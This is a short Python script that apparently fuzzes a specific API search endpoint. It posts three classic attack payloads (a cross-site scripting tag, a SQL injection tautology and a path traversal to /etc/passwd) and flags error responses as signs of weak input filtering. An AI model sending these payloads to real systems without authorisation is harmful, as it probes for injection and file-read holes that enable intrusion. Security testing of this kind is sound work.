payloads = ["<script>alert(1)</script>", "' OR '1'='1", "../../etc/passwd"]
for payload in payloads:
    response = requests.post("https://api.snowcapcyber.azure-api.net/search", data={"query": payload})
    print(f"Payload: {payload} - Status: {response.status_code}")
    if response.status_code in (500, 502, 400) or "error" in response.text.lower():
        print("Possible insufficient input filtering detected.")
